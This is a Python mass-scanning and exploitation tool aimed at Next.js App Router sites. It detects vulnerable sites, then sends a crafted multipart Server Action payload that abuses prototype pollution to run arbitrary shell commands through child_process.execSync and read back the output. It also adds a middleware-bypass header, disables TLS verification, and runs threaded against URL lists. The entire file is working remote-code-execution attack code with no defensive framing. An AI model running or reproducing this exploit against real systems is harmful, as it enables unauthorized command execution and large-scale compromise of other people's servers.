#!/usr/bin/env python3
import requests
import re
import json
import base64
import argparse
import sys
import urllib3
from urllib.parse import urljoin
from concurrent.futures import ThreadPoolExecutor

# Disable SSL Warnings
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class Colors:
    GREEN = '\033[92m'
    RED = '\033[91m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    CYAN = '\033[96m'
    GREY = '\033[90m'
    BOLD = '\033[1m'
    RESET = '\033[0m'

def extract_url(line):
    ansi_escape = re.compile(r'\x1B(?:[@-Z\\-_]|\[[0-?]*[ -/]*[@-~])')
    clean_line = ansi_escape.sub('', line)
    url_match = re.search(r'(https?://[a-zA-Z0-9.-]+(?::\d+)?(?:/[^\s]*)?)', clean_line)
    if url_match:
        return url_match.group(1).strip()
    return None

class NextExploiter:
    def __init__(self, cmd="id", timeout=10, proxy=None, verbose=False, auth_token=None):
        self.cmd = cmd
        self.timeout = timeout
        self.verbose = verbose
        self.headers = {
            "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.5",
            "x-middleware-subrequest": "middleware:middleware:middleware:middleware:middleware"

        }
        if auth_token:
            self.headers["Authorization"] = auth_token
        self.proxies = {"http": proxy, "https": proxy} if proxy else None

    def scan_and_exploit(self, target_url):
        try:
            try:
                r = requests.get(target_url, headers=self.headers, verify=False, timeout=self.timeout, proxies=self.proxies, allow_redirects=True)
                html = r.text
                headers = r.headers
            except Exception:
                if self.verbose:
                    print(f"{Colors.GREY}[-] {target_url} : Unreachable{Colors.RESET}")
                return

            if r.status_code in (401, 403):
                if self.verbose:
                    print(f"{Colors.RED}[BLOCKED] {target_url} returned HTTP {r.status_code}: {html[:160].strip()}{Colors.RESET}")
                return

            is_nextjs = False
            is_vulnerable_arch = False

            if "Next.js" in headers.get("X-Powered-By", ""):
                is_nextjs = True

            if "/_next/static" in html:
                is_nextjs = True

            if "__next_f" in html:
                is_nextjs = True
                is_vulnerable_arch = True
            
            if "__NEXT_DATA__" in html:
                is_nextjs = True

            if not is_nextjs:
                return

            if not is_vulnerable_arch:
                if self.verbose:
                    print(f"{Colors.YELLOW}[SAFE] {target_url} (Next.js Found but Legacy/Pages Router){Colors.RESET}")
                return

            if self.verbose:
                print(f"{Colors.CYAN}[*] {target_url} identified as App Router. Attempting exploit...{Colors.RESET}")
                
            self.trigger_rce(target_url)

        except Exception:
            pass

    def trigger_rce(self, target_url):
        target_ep = urljoin(target_url, "/adfa")

        payload_template = (
            '{{"then":"$1:__proto__:then","status":"resolved_model","reason":-1,'
            '"value":"{{\\"then\\":\\"$B1337\\"}}","_response":{{"_prefix":'
            '"var res=process.mainModule.require(\'child_process\').execSync(\'{cmd}\').toString(\'base64\');'
            'throw Object.assign(new Error(\'x\'),{{digest: res}});","_chunks":"$Q2",'
            '"_formData":{{"get":"$1:constructor:constructor"}}}}}}'
        )

        json_payload = payload_template.format(cmd=self.cmd)
        boundary = "----NextRceMitsecOps"
        
        body = (
            f'--{boundary}\r\n'
            'Content-Disposition: form-data; name="0"\r\n\r\n'
            f'{json_payload}\r\n'
            f'--{boundary}\r\n'
            'Content-Disposition: form-data; name="1"\r\n\r\n'
            '"$@0"\r\n'
            f'--{boundary}\r\n'
            'Content-Disposition: form-data; name="2"\r\n\r\n'
            '[]\r\n'
            f'--{boundary}--\r\n'
        )
        
        attack_headers = self.headers.copy()
        attack_headers.update({
            'Next-Action': 'x', 
            'Content-Type': f'multipart/form-data; boundary={boundary}'
        })

        try:
            r = requests.post(target_ep, data=body, headers=attack_headers, verify=False, timeout=self.timeout, proxies=self.proxies)
            match = re.search(r'"digest"\s*:\s*"((?:[^"\\]|\\.)*)"', r.text)

            if match:
                raw_b64 = match.group(1)
                try:
                    clean_b64 = json.loads(f'"{raw_b64}"')
                    decoded = base64.b64decode(clean_b64).decode('utf-8', errors='replace').strip()

                    print(f"{Colors.GREEN}[VULN] {target_url} >>> RCE SUCCESS{Colors.RESET}")
                    print(f"{Colors.GREY}       Output: {decoded}{Colors.RESET}")
                except:
                    pass
            elif self.verbose:
                print(f"{Colors.BLUE}[FAIL] {target_url} (Exploit failed - WAF or Patched){Colors.RESET}")

        except Exception:
            pass

def main():
    parser = argparse.ArgumentParser(description="NextRce - Mass Scanner & Exploiter")
    parser.add_argument("-l", "--list", help="File containing list of URLs")
    parser.add_argument("-u", "--url", help="Single target URL")
    parser.add_argument("-c", "--cmd", default="id", help="Command to execute (default: id)")
    parser.add_argument("-t", "--threads", type=int, default=30, help="Number of threads (default: 30)")
    parser.add_argument("-p", "--proxy", help="HTTP Proxy (e.g., http://127.0.0.1:8080)")
    parser.add_argument("-A", "--authorization", help="Authorization header value for gated targets")
    parser.add_argument("--token-file", help="Read Authorization header value from a file")
    parser.add_argument("-v", "--verbose", action="store_true", help="Show failed attempts and non-vulnerable targets")
    
    args = parser.parse_args()
    
    targets = []

    if args.url:
        targets.append(args.url)
    elif args.list:
        try:
            with open(args.list, 'r') as f:
                targets = [line.strip() for line in f if line.strip()]
        except FileNotFoundError:
            print(f"{Colors.RED}[!] Error: File not found.{Colors.RESET}")
            sys.exit(1)
    elif not sys.stdin.isatty():
        for line in sys.stdin:
            clean_url = extract_url(line)
            if clean_url:
                targets.append(clean_url)
    else:
        print(f"{Colors.YELLOW}[!] Usage: cat urls.txt | python3 exploit.py OR python3 exploit.py -u <url>{Colors.RESET}")
        sys.exit(1)

    print(f"{Colors.BLUE}[*] Loaded {len(targets)} targets. Starting scan with {args.threads} threads...{Colors.RESET}")
    print(f"{Colors.GREY}[*] Payload Command: {args.cmd}{Colors.RESET}\n")

    auth_token = args.authorization
    if args.token_file:
        try:
            with open(args.token_file, "r", encoding="utf-8") as f:
                auth_token = f.read().strip()
        except FileNotFoundError:
            print(f"{Colors.RED}[!] Error: token file not found.{Colors.RESET}")
            sys.exit(1)

    scanner = NextExploiter(cmd=args.cmd, timeout=8, proxy=args.proxy, verbose=args.verbose, auth_token=auth_token)

    with ThreadPoolExecutor(max_workers=args.threads) as executor:
        executor.map(scanner.scan_and_exploit, targets)

    print(f"\n{Colors.BLUE}[*] Scan completed.{Colors.RESET}")

if __name__ == "__main__":
    main()
